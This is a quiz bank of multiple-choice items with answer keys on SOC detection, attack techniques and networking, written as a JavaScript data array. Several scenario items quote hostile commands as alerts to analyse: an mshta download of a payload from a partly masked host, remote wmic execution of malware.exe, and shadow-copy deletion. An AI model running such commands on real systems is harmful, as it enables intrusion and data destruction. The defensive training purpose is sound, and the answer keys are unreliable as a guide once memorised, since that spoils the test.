  {id:165,cat:"cybersecurity",diff:"intermediate",q:"What is the difference between black-box and white-box pen testing?",opts:["Black-box tests internal; white-box tests external","Black-box: no prior knowledge (simulates external attacker); white-box: full knowledge including source code and architecture","Black-box is automated; white-box is manual","Black-box is for networks; white-box is for apps only"],ans:1,exp:"Black-box simulates an external attacker with no knowledge. White-box provides full access (source code, architecture). Grey-box is between the two."},
  {id:166,cat:"cybersecurity",diff:"advanced",q:"What is a use-after-free vulnerability?",opts:["Reusing freed memory where the allocation may have been reallocated — causes type confusion or attacker-controlled writes","Using a function after its library unloads","Accessing a file after deletion","Re-entering a crypto function before completion"],ans:0,exp:"UAF occurs when code uses a pointer after the memory was freed. If an attacker controls what's allocated in that space, they can achieve controlled-read or code execution."},
  {id:167,cat:"cybersecurity",diff:"advanced",q:"What is Return Oriented Programming (ROP)?",opts:["A secure coding technique reusing safe library functions","Chaining existing code snippets (gadgets ending in RET) to execute arbitrary logic without injecting new code — bypasses NX/DEP","Reusing old CVEs on new software versions","A memory-safe replacement for stack-based code execution"],ans:1,exp:"ROP bypasses NX/DEP by chaining existing executable code gadgets. Attacker controls the stack to chain operations achieving arbitrary computation without injecting shellcode."},
  {id:168,cat:"cybersecurity",diff:"advanced",q:"What is a BYOVD attack?",opts:["Loading a vulnerable signed driver to gain kernel-level code execution and disable security tools","Using a legitimate driver to proxy malware execution","Exploiting DMA for kernel access","Abusing printer driver for lateral movement"],ans:0,exp:"BYOVD loads a legitimate but vulnerable signed driver, exploits it for kernel-level code execution — bypassing Secure Boot and killing EDR/AV from kernel space."},
  {id:169,cat:"soc_l1",diff:"basic",q:"What is a playbook in SOC operations?",opts:["A training manual for new analysts","A documented step-by-step procedure for responding to a specific incident type","A list of all active security tools","A log of all past incidents"],ans:1,exp:"A playbook is a standardized set of steps for a specific incident type (phishing, ransomware). Ensures consistent, efficient response regardless of which analyst handles it."},
  {id:170,cat:"soc_l1",diff:"basic",q:"What does TTP stand for in threat intelligence?",opts:["Threat, Target, and Prevention — a threat summary","Tactics, Techniques, and Procedures — how adversaries operate (more durable than IOCs)","Time, Threat, and Priority — incident classification","Technical Threat Profile — a vendor report"],ans:1,exp:"TTPs describe adversary behavior patterns. Unlike IOCs (IPs/hashes) which change per campaign, TTPs are consistent behaviors across campaigns — hunting for TTPs catches attackers with new infrastructure."},
  {id:171,cat:"soc_l1",diff:"basic",q:"What is PowerShell Script Block Logging (Event 4104)?",opts:["Logs PowerShell installation events","Logs the deobfuscated PowerShell code before execution — captures attacks even with -EncodedCommand or obfuscation","Logs only PowerShell errors","Records PowerShell module imports"],ans:1,exp:"Script Block Logging (Event 4104) logs the actual code being executed, decoded. Even with -EncodedCommand or string concatenation, it shows the real command at execution time."},
  {id:172,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: You receive: 'mshta.exe http://45.33.x.x/payload.hta' in Event 4688. mshta.exe's parent is winword.exe. What is occurring?",opts:["Normal Office feature loading web content","T1566.001 (Phishing) + T1218.005 (mshta abuse) — Office macro used mshta to download/execute an HTA payload","A legitimate web application component","Windows Defender downloading a scan module"],ans:1,exp:"winword.exe spawning mshta.exe with a URL = macro-based malware delivery via mshta (T1218.005). mshta should never make outbound connections or be spawned by Office apps. Isolate, investigate the email source."},
  {id:173,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: Alert: 'wmic.exe process call create \\\\TARGET\\C$\\malware.exe'. Source is WKSTN-05, target is SERVER-DB. What technique is this?",opts:["Normal Windows remote management","Lateral movement via WMI remote process creation (T1047) — malware is spreading from the workstation to the DB server","Scheduled task creation for remote execution","A legitimate database maintenance script"],ans:1,exp:"wmic process call create targeting a remote host via UNC path = WMI lateral movement (T1047). Workstation to DB server = escalation toward high-value target. Isolate both, check what malware.exe does."},
  {id:174,cat:"soc_l2",diff:"intermediate",q:"What is Cobalt Strike Beacon?",opts:["A network vulnerability scanner","A C2 implant providing remote access, lateral movement, credential dumping, and post-exploitation capabilities — widely abused by ransomware groups","An open-source SIEM platform","A Windows hardening tool"],ans:1,exp:"Cobalt Strike Beacon is a legitimate commercial red team C2 payload widely abused by APTs and ransomware groups. Its malleable C2 profiles make detection harder."},
  {id:175,cat:"soc_l2",diff:"intermediate",q:"What is the Windows Registry Run key used for by attackers?",opts:["Storing application license keys","Persistence — adding programs to auto-run at user login (T1547.001)","Storing recent file history","Network configuration settings"],ans:1,exp:"HKCU/HKLM \\Software\\Microsoft\\Windows\\CurrentVersion\\Run = autostart programs. Malware adds entries here for user/system persistence. Monitor Event 4657 or Sysmon Event 13 for Run key modifications."},
  {id:176,cat:"soc_l2",diff:"advanced",q:"What is a Silver Ticket attack?",opts:["A less privileged version of Golden Ticket that compromises the entire domain","Forging a Kerberos TGS for a specific service using the service account's NTLM hash — more targeted, harder to detect than Golden Ticket","A certificate-based Kerberos attack","An attack targeting Microsoft Silver cloud services"],ans:1,exp:"Silver Ticket forges a TGS using a service account hash — no need to touch the KDC. Limited to one service, but harder to detect because the KDC is never involved."},
  {id:177,cat:"soc_l2",diff:"advanced",q:"What is Constrained Delegation abuse?",opts:["Abusing GPO delegation to push malicious policies","Exploiting a service account's Constrained Delegation config to impersonate any user to the delegated services via S4U2Self/S4U2Proxy","Delegating domain admin to a low-privileged account","Abusing DC replication delegation rights"],ans:1,exp:"Constrained Delegation with S4U extensions lets the service account impersonate any user (including Domain Admin) to the delegated services, without their password."},
  {id:178,cat:"soc_l2",diff:"advanced",q:"What is the PrintNightmare vulnerability (CVE-2021-34527)?",opts:["Windows Print Spooler allowing unauthenticated remote code execution or local privilege escalation via malicious DLL loading","A MITM attack against IPP printing","A GDI+ print rendering buffer overflow","A PDF printer NTLM hash capture exploit"],ans:0,exp:"PrintNightmare exploits Windows Print Spooler. RCE: remote non-admin users install print drivers with malicious DLLs. LPE: local users escalate to SYSTEM. Widely exploited in 2021."},
  {id:179,cat:"soc_l2",diff:"advanced",q:"What is Zerologon (CVE-2020-1472)?",opts:["A Windows DNS vulnerability allowing unauthenticated zone transfer","A critical AD vulnerability allowing unauthenticated attackers to set a DC computer account password to empty and take over the domain","A zero-day in Windows logon screen","A Netlogon service hash capture exploit"],ans:1,exp:"Zerologon exploits a cryptographic flaw in the Netlogon protocol. An attacker on the network can set any DC's password to empty, authenticate as the DC, and immediately compromise the domain."},
  {id:180,cat:"soc_l2",diff:"advanced",q:"What is token impersonation and what privilege enables it?",opts:["Creating a new Windows token with forged privileges","Stealing a privileged process's access token and using it to spawn elevated processes — requires SeImpersonatePrivilege","Modifying a token's ACL to add privileges","Injecting a token into the kernel"],ans:1,exp:"Token impersonation duplicates a higher-privileged process's access token and uses it to spawn processes with that privilege. Requires SeImpersonatePrivilege. Used by Incognito, Mimikatz token::elevate."},

  // ── MORE SOC SCENARIO QUESTIONS ──
  {id:181,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: Event Log shows the Security log was cleared (Event 1102) at 22:47, followed by 4 new admin accounts created (Event 4720) at 22:48–22:51. What is the attacker doing?",opts:["Routine IT cleanup before a system migration","Covering tracks then establishing persistence — a classic post-exploitation sequence","Automated system hardening script","Domain controller backup procedure"],ans:1,exp:"Log clearing (1102) to remove evidence → new admin accounts (4720) for persistent access = attacker covering tracks and establishing persistence before potential detection. All 4 accounts need disabling, full IR initiated."},
  {id:182,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: NetFlow shows internal host 10.10.5.20 scanning ports 445, 3389, 22 on all /16 internal hosts over 10 minutes. 10.10.5.20 is a developer workstation. What is this?",opts:["Normal developer tooling for network discovery","Internal reconnaissance/lateral movement scanning — T1046 (Network Service Scanning) from a likely compromised workstation","Authorized IT asset management scan","Antivirus signature update check"],ans:1,exp:"A developer workstation scanning all internal IPs for 445/3389/22 = either compromised and running automated recon, or an unauthorized scan. In either case — isolate, investigate. This is T1046."},
  {id:183,cat:"soc_l2",diff:"intermediate",q:"SCENARIO: You're reviewing a phishing email. The sender is 'finance@micros0ft.com', the email has a .docm attachment 'Q3_Invoice.docm', and passed SPF/DKIM checks. What should you investigate?",opts:["Nothing — it passed SPF/DKIM so it's legitimate","The domain 'micros0ft.com' is a typosquat (0 instead of o). Passing SPF means the attacker owns and correctly configured the fake domain. The .docm will likely contain a macro payload","Report as spam only — SPF/DKIM failure would be the only concern","Just scan the attachment with AV"],ans:1,exp:"Typosquat domain + .docm + SPF/DKIM passing (attacker properly configured their fake domain) = highly sophisticated phishing. Extract the macro, sandbox the document. Block the domain at email gateway."},
  {id:184,cat:"soc_l2",diff:"advanced",q:"SCENARIO: YARA scan finds a match for Cobalt Strike Beacon in notepad.exe memory. Sysmon shows notepad.exe was spawned by explorer.exe but its network connections go to 185.x.x.x:443. There is no notepad.exe on disk. What technique is present?",opts:["A legitimate notepad.exe process connecting to Microsoft servers","Process hollowing or reflective injection — Cobalt Strike Beacon injected into notepad.exe running from memory with no disk artifact","A corrupted notepad.exe installation","Windows error reporting sending crash data"],ans:1,exp:"notepad.exe with Beacon YARA hit + no disk artifact + C2 connection = process hollowing or reflective DLL injection. The legitimate notepad process was hollowed and replaced with Beacon. Memory forensics required."},
  {id:185,cat:"soc_l2",diff:"advanced",q:"SCENARIO: You discover that service account 'svc_backup' has GenericAll rights on Domain Admins group (found via BloodHound). The backup service is running on a server accessible to the IT helpdesk. What is the attack path?",opts:["No risk — service accounts need domain rights to function","Compromise IT helpdesk → pivot to backup server → dump svc_backup credentials → use GenericAll to add attacker account to Domain Admins → full domain compromise","The service account cannot be used interactively so there's no risk","This is a standard backup service configuration"],ans:1,exp:"GenericAll on Domain Admins = any account with GenericAll can add members. IT helpdesk → backup server → svc_backup creds → add to Domain Admins = full domain compromise. Fix: remove GenericAll, use least privilege."},
  {id:186,cat:"soc_l2",diff:"advanced",q:"SCENARIO: During a ransomware IR, you find the timeline: Day 1: Phishing email opened. Day 3: C2 beacon established. Day 7: Lateral movement, 15 hosts compromised. Day 10: vssadmin delete shadows on all hosts. Day 10: Ransomware deployed. What should have triggered detection at Day 3?",opts:["The phishing email at Day 1 should have been the primary detection point","C2 beaconing (consistent outbound connections with regular intervals to a suspicious domain) should have been detected at Day 3 — this was the earliest actionable detection opportunity","Lateral movement at Day 7 was the right detection point","Ransomware at Day 10 is the expected detection time"],ans:1,exp:"Day 3 C2 establishment = first automated detection opportunity (NetFlow beaconing, DNS analysis, proxy category). Days 1-3 pre-detection = initial access window. Fixing beaconing detection would have contained this to 2 hosts instead of 15."},

  // ── MORE NETWORKING / CYBER FILL ──
  {id:187,cat:"networking",diff:"advanced",q:"What is a TCP RST injection attack?",opts:["Flooding a target with RST packets to exhaust resources","Spoofing RST packets to terminate legitimate TCP connections — used to hijack sessions or disrupt communications","A DoS variant exploiting TCP windowing","A technique to bypass TCP sequence number checks"],ans:1,exp:"RST injection sends forged RST packets with correct sequence numbers to forcibly terminate TCP connections. Used for session hijacking, censorship (GFW), and IDS evasion."},
  {id:188,cat:"cybersecurity",diff:"advanced",q:"What is kernel ASLR (KASLR)?",opts:["Kernel-level authentication for signed Linux modules","Randomizing the kernel's base address in memory at boot to make kernel exploits unreliable without an info leak","A kernel-level IDS randomizing security checks","ACL enforcement in the Linux kernel"],ans:1,exp:"KASLR randomizes where the kernel loads in virtual memory. Exploitation requires an info leak to find the actual kernel base before crafting a reliable exploit."},
  {id:189,cat:"soc_l1",diff:"intermediate",q:"What is Sigma and why does it matter for SOC teams?",opts:["A commercial SIEM platform","A generic, open detection rule format convertible to any SIEM query language — enables sharing detections across platforms","A network protocol analyzer","A YARA variant for network-based detection"],ans:1,exp:"Sigma rules are generic detection logic convertible to Splunk SPL, Elastic EQL, QRadar AQL, and others. SOC teams can share and import community detections across SIEM platforms."},
  {id:190,cat:"soc_l2",diff:"advanced",q:"What does MITRE D3FEND provide?",opts:["A red team planning framework","A knowledge base of defensive countermeasures mapped to ATT&CK offensive techniques","A vulnerability database complementing CVE","A threat actor profiling database"],ans:1,exp:"MITRE D3FEND maps defensive techniques (hardening, detecting, isolating, deceiving, evicting) to ATT&CK offensive techniques, enabling structured defensive coverage analysis."},
  {id:191,cat:"soc_l2",diff:"intermediate",q:"What is the Diamond Model of Intrusion Analysis?",opts:["A four-phase incident response model","An analytical model representing intrusions as relationships between adversary, infrastructure, capability, and victim","A risk scoring framework","A network segmentation model"],ans:1,exp:"Diamond Model: every intrusion = Adversary + Infrastructure + Capability + Victim. Used for campaign tracking, attribution, and threat intelligence correlation."},
  {id:192,cat:"cybersecurity",diff:"intermediate",q:"What is a purple team exercise?",opts:["An independent security audit","A collaborative exercise where red team (attack) and blue team (defend) work together to improve detection coverage","A compliance-focused review","A social engineering assessment for executives"],ans:1,exp:"Purple teaming: red team executes specific ATT&CK techniques while blue team validates detection. Together they identify gaps and improve detection rules and coverage."},
  {id:193,cat:"soc_l2",diff:"advanced",q:"What is shadow credentials abuse in AD?",opts:["Stealing credentials from VSS shadow copies","Adding a certificate credential to msDS-KeyCredentialLink to enable passwordless Kerberos authentication as the target account","Creating mirror shadow accounts","Exfiltrating AD database via shadow copies"],ans:1,exp:"Shadow Credentials adds a Key Trust credential to the victim's msDS-KeyCredentialLink. The attacker then obtains a TGT using their certificate — no password needed."},
  {id:194,cat:"networking",diff:"intermediate",q:"What is network segmentation's security benefit?",opts:["Speeds up data transmission between systems","Limits breach blast radius — compromise in one segment can't directly reach others","Assigns static IPs to critical servers","Encrypts all internal network communication"],ans:1,exp:"Segmentation (firewalls, VLANs, subnets) contains breaches. A compromised user workstation still can't directly reach the OT network or database servers in a well-segmented environment."},
  {id:195,cat:"soc_l1",diff:"basic",q:"What is the MITRE ATT&CK framework?",opts:["A malware detection database","A knowledge base of real-world adversary tactics, techniques, and procedures used for detection engineering and coverage measurement","A certification program for SOC analysts","A compliance standard for security operations"],ans:1,exp:"MITRE ATT&CK documents real-world adversary behaviors. SOC teams use it for detection engineering, threat hunting, coverage assessment, and incident attribution."},
  {id:196,cat:"soc_l2",diff:"intermediate",q:"What is Atomic Red Team?",opts:["A vendor-neutral firewall testing framework","A library of small, reproducible ATT&CK technique simulations used to validate SIEM detection coverage","A red team engagement methodology","A commercial pen testing platform"],ans:1,exp:"Atomic Red Team (Red Canary) provides atomic tests — tiny ATT&CK technique simulations. SOC teams run them to verify detection rules fire correctly and identify coverage gaps."},
  {id:197,cat:"cybersecurity",diff:"intermediate",q:"What is vishing?",opts:["A visual phishing attack using fake website clones","Voice phishing — phone calls impersonating IT support, banks, or government to trick victims into revealing credentials","A phishing attack via video conferencing","A variant of SMS phishing"],ans:1,exp:"Vishing (voice phishing) uses calls to impersonate trusted entities. Increasingly automated with AI voice synthesis. Target: OTP codes, account resets, wire transfers."},
  {id:198,cat:"networking",diff:"intermediate",q:"What is ICMP redirect and how can it be abused?",opts:["A routing optimization message that attackers spoof to redirect victim traffic through attacker-controlled hosts","An error message indicating TTL expiration","A network discovery message used by OSPF","A gateway announcement broadcast"],ans:0,exp:"ICMP redirect tells a host to use a better route. Attackers spoof these to perform MITM by redirecting traffic through themselves. Modern OSes should disable ICMP redirect acceptance."},
  {id:199,cat:"soc_l1",diff:"intermediate",q:"What does Windows Event ID 4776 indicate?",opts:["Kerberos TGT request","NTLM credential validation attempt by the DC — repeated failures indicate NTLM brute force or PtH probing","Scheduled task created","Group Policy applied"],ans:1,exp:"Event 4776 = DC validating NTLM credentials. Frequent 4776 failures from one host = NTLM brute force or Pass-the-Hash probing. Monitor for Source Workstation anomalies."},
  {id:200,cat:"soc_l2",diff:"advanced",q:"What does Sysmon Event ID 8 (CreateRemoteThread) targeting lsass.exe indicate?",opts:["Normal Windows security subsystem activity","DLL injection for credential dumping — code injected into lsass.exe to read its memory and extract password hashes","A Windows Defender scan of LSASS","A memory integrity check"],ans:1,exp:"CreateRemoteThread into lsass.exe (Event 8) = DLL injection targeting LSASS for credential dumping (e.g., Mimikatz). Should immediately trigger L2 escalation and host isolation."},

  // ── FINAL BATCH: More scenarios and deep SOC ──
  {id:201,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: A user reports 'my screen went black for 5 seconds and now I have a new desktop shortcut I didn't create'. What should you check first?",opts:["Reboot the computer and close the ticket","Check Event 4688 for process creation, 4720 for account changes, and EDR for any new executables or persistence mechanisms since the reported time","Ask the user to delete the shortcut","Check for driver updates from the manufacturer"],ans:1,exp:"Black screen + mystery shortcut = likely malware execution or attacker connecting via RDP. Check 4688 for new processes, 4720 for accounts, EDR for new files/registry changes. The shortcut itself is a forensic artifact."},
  {id:202,cat:"soc_l2",diff:"intermediate",q:"What is Pass-the-Ticket (PtT)?",opts:["Cracking a Kerberos ticket's encryption","Stealing and injecting a valid Kerberos ticket into the current session to authenticate as the ticket's owner","Forging a new TGT with the KRBTGT hash","Intercepting Kerberos exchanges"],ans:1,exp:"PtT injects a stolen Kerberos ticket (harvested with Mimikatz or Rubeus klist) into the current logon session. The attacker authenticates as the ticket owner without credentials or cracking."},
  {id:203,cat:"soc_l2",diff:"advanced",q:"What is Overpass-the-Hash (OPtH)?",opts:["Cracking an NTLM hash using rainbow tables","Converting a stolen NTLM hash into a Kerberos TGT to get full Kerberos authentication from a captured hash","Passing an NTLM hash via NTLM authentication","Forging a Kerberos ticket from a service account hash"],ans:1,exp:"OPtH takes an NTLM hash and uses it to request a Kerberos TGT, converting an NTLM hash into full Kerberos access while bypassing pure NTLM-based detection."},
  {id:204,cat:"cybersecurity",diff:"advanced",q:"What is a heap spray attack?",opts:["Overflowing the stack to overwrite return addresses","Filling the heap with NOP sleds and shellcode copies so a memory corruption bug reliably lands in attacker code","Spraying memory with random data to cause a crash","Large heap allocations to exhaust memory"],ans:1,exp:"Heap spraying fills heap with NOP sleds + shellcode. When a UAF or type confusion jumps to a semi-random heap address, it's likely to land in the sprayed code."},
  {id:205,cat:"soc_l2",diff:"advanced",q:"What does AppLocker provide for defense?",opts:["A Windows feature locking the Start menu","Application whitelisting using publisher, path, or hash rules — prevents unauthorized executables and LOLBin abuse (T1218 mitigation)","An AppArmor equivalent for file system access restriction","A browser lockdown tool"],ans:1,exp:"AppLocker enforces application whitelisting. Prevents unauthorized executables, scripts, and LOLBin abuse. Attackers attempt bypasses via trusted folders or unsigned scripts."},
  {id:206,cat:"soc_l2",diff:"advanced",q:"What is NTLM relay and what tool is commonly used?",opts:["Cracking NTLM hashes with GPU acceleration","Forwarding a captured NTLM auth challenge/response to a target server to authenticate as the victim — ntlmrelayx is commonly used","Replaying a Kerberos ticket on the same host","Using NTLM for traffic decryption"],ans:1,exp:"NTLM relay (ntlmrelayx) captures NTLM auth attempts and relays them to target servers before expiry. Can relay to SMB, LDAP, or MSSQL to gain access without cracking the hash."},
  {id:207,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: Alert: Multiple Event 4625 failures with LogonType 3 (network) from WKSTN-22 targeting 50 different servers in 3 minutes. What is the best description?",opts:["A user accidentally hitting caps lock while accessing multiple shares","Automated lateral movement credential spraying from a compromised workstation","A scheduled task performing network discovery","Antivirus running signature updates across servers"],ans:1,exp:"LogonType 3 failures from one source to many targets rapidly = automated lateral movement (credential spray or Pass-the-Hash spray). WKSTN-22 is compromised. Isolate immediately, investigate what's running on it."},
  {id:208,cat:"soc_l2",diff:"intermediate",q:"What is YARA used for in threat detection?",opts:["Network traffic signature matching","Identifying and classifying malware using pattern-matching rules based on strings and binary sequences","Automated vulnerability scanning","SIEM correlation across multiple sources"],ans:1,exp:"YARA defines characteristics (strings, byte patterns, file structure) matching specific malware families. Used in threat hunting, malware analysis, EDR detection, and sandbox analysis."},
  {id:209,cat:"cybersecurity",diff:"intermediate",q:"What is smishing?",opts:["A network-level SMS protocol attack","Phishing via SMS text messages — malicious links or social engineering sent to mobile phones","An attack targeting SS7 telecom","Spoofing mobile caller ID"],ans:1,exp:"Smishing (SMS phishing) sends fraudulent texts mimicking banks, delivery services, or government agencies, urging recipients to click malicious links or call fake numbers."},
  {id:210,cat:"soc_l2",diff:"advanced",q:"SCENARIO: Threat intelligence indicates APT-X uses T1055.012 (Process Doppelgänging) for initial execution. Your EDR shows ntdll.dll being called with TxF (Transactional NTFS) file operations followed by process creation from a temp path. What is happening?",opts:["Normal Windows application installation using transactional file operations","Process Doppelgänging — using Windows Transactional NTFS to create a process from a malicious file that's never written to disk in a standard way, evading file-based scanning","A legitimate disk optimization operation","Windows Defender sandboxing a suspicious file"],ans:1,exp:"Process Doppelgänging uses TxF to create a transaction, write malicious code, create a process from it, then roll back the transaction — the file appears to never be written. Detected only by behavioral analysis, not file scanning."},

  // ════════════════════════════════════════════════════════════
  // BATCH 3 — 290 NEW QUESTIONS (ids 211–500)
  // All options are short and unambiguous — no long-answer bias
  // ════════════════════════════════════════════════════════════

  // ── NETWORKING BASIC B3 ──
  {id:211,cat:"networking",diff:"basic",q:"Which port does Telnet use?",opts:["21","22","23","25"],ans:2,exp:"Telnet uses port 23. It transmits all data including passwords in cleartext. Replaced by SSH (port 22) for secure remote access."},
  {id:212,cat:"networking",diff:"basic",q:"What does the acronym 'IP' stand for?",opts:["Internal Protocol","Internet Protocol","Integrated Packet","Interconnect Process"],ans:1,exp:"IP (Internet Protocol) is the Layer 3 protocol responsible for addressing and routing packets across networks."},
  {id:213,cat:"networking",diff:"basic",q:"Which layer of the OSI model does a switch operate on?",opts:["Layer 1","Layer 2","Layer 3","Layer 4"],ans:1,exp:"Switches operate at Layer 2 (Data Link) using MAC addresses. Layer 3 switches also perform routing."},
  {id:214,cat:"networking",diff:"basic",q:"What is the main purpose of ICMP?",opts:["Transfer files","Assign IP addresses","Error reporting and diagnostics","Encrypt traffic"],ans:2,exp:"ICMP reports errors (unreachable, TTL expired) and supports diagnostics via ping and traceroute."},
  {id:215,cat:"networking",diff:"basic",q:"What is a unicast transmission?",opts:["One-to-all delivery","One-to-one delivery","One-to-group delivery","All-to-one delivery"],ans:1,exp:"Unicast sends packets from one source to one specific destination. Contrast: broadcast (one-to-all), multicast (one-to-group)."},
  {id:216,cat:"networking",diff:"basic",q:"What does HTTP stand for?",opts:["Hyper Text Transfer Protocol","High Traffic Transmission Protocol","Host Transfer Text Process","Hybrid Text Transport Protocol"],ans:0,exp:"HTTP (Hyper Text Transfer Protocol) is the application-layer protocol for web communication on port 80."},
  {id:217,cat:"networking",diff:"basic",q:"Which class of IP address starts with bits 1110?",opts:["Class A","Class B","Class C","Class D"],ans:3,exp:"Class D addresses (224.0.0.0–239.255.255.255) start with 1110 and are reserved for multicast group communication."},
  {id:218,cat:"networking",diff:"basic",q:"What does a /16 subnet mask equal in dotted decimal?",opts:["255.0.0.0","255.255.0.0","255.255.255.0","255.128.0.0"],ans:1,exp:"/16 = 16 bits set = 255.255.0.0. Provides 65,534 usable host addresses."},
  {id:219,cat:"networking",diff:"basic",q:"What is the maximum data unit size at the network layer called?",opts:["Frame","Segment","Packet","MTU"],ans:3,exp:"MTU (Maximum Transmission Unit) is the largest packet size a network can carry. Ethernet MTU is typically 1500 bytes."},
  {id:220,cat:"networking",diff:"basic",q:"Which protocol is used to transfer files over port 21?",opts:["SFTP","HTTP","FTP","TFTP"],ans:2,exp:"FTP uses ports 20 (data) and 21 (control). It is insecure — credentials sent in cleartext. Use SFTP or FTPS instead."},
  {id:221,cat:"networking",diff:"basic",q:"What is the purpose of port 443?",opts:["Unencrypted web traffic","Encrypted web traffic (HTTPS)","Email submission","DNS queries"],ans:1,exp:"Port 443 is used by HTTPS — HTTP over TLS. Provides encrypted web communication."},
  {id:222,cat:"networking",diff:"basic",q:"What does 'full duplex' mean?",opts:["One device transmits at a time","Both devices can transmit simultaneously","Half the bandwidth in each direction","Requires two cables"],ans:1,exp:"Full duplex allows simultaneous two-way communication. Modern switched Ethernet is full duplex, doubling effective bandwidth."},
  {id:223,cat:"networking",diff:"basic",q:"Which IPv6 address is the loopback?",opts:["::0","::1","FE80::1","FF02::1"],ans:1,exp:"::1 is the IPv6 loopback equivalent of 127.0.0.1. Traffic sent to ::1 stays on the local machine."},
  {id:224,cat:"networking",diff:"basic",q:"What is a packet?",opts:["Layer 2 data unit","Layer 3 data unit with header and payload","Layer 4 data unit","Physical signal encoding"],ans:1,exp:"A packet is the Layer 3 PDU containing source/destination IPs, TTL, and payload. Frames encapsulate packets at Layer 2."},
  {id:225,cat:"networking",diff:"basic",q:"What does 'bandwidth' measure?",opts:["Signal delay across a link","Maximum data transfer rate of a link","Number of simultaneous connections","Packet loss percentage"],ans:1,exp:"Bandwidth is the maximum data transfer rate of a network link, measured in bps, Mbps, or Gbps."},

  // ── NETWORKING INTERMEDIATE B3 ──
  {id:226,cat:"networking",diff:"intermediate",q:"What does BGP stand for?",opts:["Basic Gateway Protocol","Border Gateway Protocol","Broadcast Group Protocol","Backbone Grouping Protocol"],ans:1,exp:"BGP (Border Gateway Protocol) is the routing protocol of the internet — routes traffic between autonomous systems (AS)."},
  {id:227,cat:"networking",diff:"intermediate",q:"What is the purpose of a proxy ARP?",opts:["Encrypts ARP traffic","A router answers ARP requests on behalf of hosts on another subnet","Assigns IPs via ARP","Blocks ARP broadcasts"],ans:1,exp:"Proxy ARP lets a router respond to ARP requests for hosts on different subnets, effectively bridging them — used when subnets lack separate gateways."},
  {id:228,cat:"networking",diff:"intermediate",q:"What is GRE tunneling?",opts:["Encrypted VPN protocol","Generic encapsulation wrapping one protocol inside IP packets","A routing protocol for SDN","A multicast group protocol"],ans:1,exp:"GRE (Generic Routing Encapsulation) wraps packets of one protocol inside IP packets. Often used with IPsec for VPN tunnels."},
  {id:229,cat:"networking",diff:"intermediate",q:"What does VXLAN provide that VLANs cannot?",opts:["Faster switching","Over 16 million unique segment IDs vs 4094 for VLANs","Encryption of traffic","Layer 3 routing"],ans:1,exp:"VXLAN uses a 24-bit VNID supporting ~16.7 million segments vs 802.1Q's 12-bit (4094). Essential for large multi-tenant cloud environments."},
  {id:230,cat:"networking",diff:"intermediate",q:"What is MPLS used for in carrier networks?",opts:["Encrypting inter-site traffic","Fast packet forwarding using labels instead of IP lookups","Dynamic IP assignment for WANs","QoS marking at the perimeter"],ans:1,exp:"MPLS (Multiprotocol Label Switching) forwards packets using short labels, bypassing complex IP route lookups — improves speed and enables traffic engineering."},
  {id:231,cat:"networking",diff:"intermediate",q:"What does NetFlow collect?",opts:["Full packet captures","Flow metadata: IPs, ports, protocol, byte counts, duration","Application payload data","DNS query logs"],ans:1,exp:"NetFlow records conversation metadata (who talked to whom, how much data, when) without capturing payload. Essential for network forensics and anomaly detection."},
  {id:232,cat:"networking",diff:"intermediate",q:"What is the purpose of DNSSEC?",opts:["Encrypt DNS queries","Add cryptographic signatures to DNS records to prevent spoofing","Speed up DNS resolution","Block malicious domains"],ans:1,exp:"DNSSEC adds digital signatures to DNS records. Resolvers validate signatures to detect DNS cache poisoning attacks."},
  {id:233,cat:"networking",diff:"intermediate",q:"Which protocol uses port 123?",opts:["SNMP","Syslog","NTP","LDAP"],ans:2,exp:"NTP (Network Time Protocol) uses UDP port 123. Accurate time is critical for log correlation and Kerberos authentication (skew limit: 5 min)."},
  {id:234,cat:"networking",diff:"intermediate",q:"What is an ACL in networking?",opts:["A routing protocol","A list of permit/deny rules applied to interface traffic based on IP, port, or protocol","A VLAN tagging standard","A spanning tree configuration"],ans:1,exp:"ACLs (Access Control Lists) filter traffic on routers and switches based on source/destination IP, port, and protocol — applied inbound or outbound on interfaces."},
  {id:235,cat:"networking",diff:"intermediate",q:"What is a site-to-site VPN?",opts:["VPN for individual remote workers","Permanent encrypted tunnel between two fixed sites","VPN using browser-based access","A temporary VPN for guest access"],ans:1,exp:"Site-to-site VPN connects two networks (e.g., headquarters to branch) with a permanent encrypted tunnel, typically using IPsec."},
  {id:236,cat:"networking",diff:"intermediate",q:"What is EVPN used for?",opts:["External VPN client management","Layer 2 network virtualization using BGP control plane — used in data center fabrics","Encrypting VLAN traffic","A replacement for OSPF"],ans:1,exp:"EVPN (Ethernet VPN) uses BGP to distribute Layer 2 and Layer 3 reachability information in modern data center fabrics and VXLAN overlays."},
  {id:237,cat:"networking",diff:"intermediate",q:"What does the TCP window size control?",opts:["Number of retries before dropping","How much data can be sent before requiring an ACK (flow control)","Maximum segment lifetime","Connection keepalive interval"],ans:1,exp:"TCP window size is the amount of unacknowledged data the sender can transmit before waiting for an ACK. Controls flow to prevent buffer overflow."},
  {id:238,cat:"networking",diff:"intermediate",q:"What is a broadcast domain?",opts:["All devices sharing the same IP subnet","All devices that receive Layer 2 broadcast frames from any member","A VLAN extended across multiple switches","Devices reachable via a single router hop"],ans:1,exp:"A broadcast domain contains all devices that receive each other's broadcasts. Routers separate broadcast domains; VLANs subdivide them on switches."},
  {id:239,cat:"networking",diff:"intermediate",q:"What protocol resolves a MAC address back to an IP address?",opts:["ARP","RARP","DHCP","DNS"],ans:1,exp:"RARP (Reverse ARP) resolves MAC addresses to IPs. Mostly obsolete — replaced by DHCP for IP assignment."},
  {id:240,cat:"networking",diff:"intermediate",q:"What is a trunk port's native VLAN?",opts:["The highest-priority VLAN","The VLAN used for untagged frames on the trunk link","The management VLAN only","VLAN 1 — always fixed"],ans:1,exp:"The native VLAN carries untagged frames on an 802.1Q trunk. If unpatched, VLAN hopping attacks exploit the native VLAN matching between two switches."},

  // ── NETWORKING ADVANCED B3 ──
  {id:241,cat:"networking",diff:"advanced",q:"What is OSPF designated router (DR) election based on?",opts:["Lowest router ID wins","Highest priority then highest router ID","Fastest link speed","Lowest IP address"],ans:1,exp:"OSPF elects a DR/BDR on multi-access networks. Highest priority (default 1) wins; tie-breaker is highest router ID."},
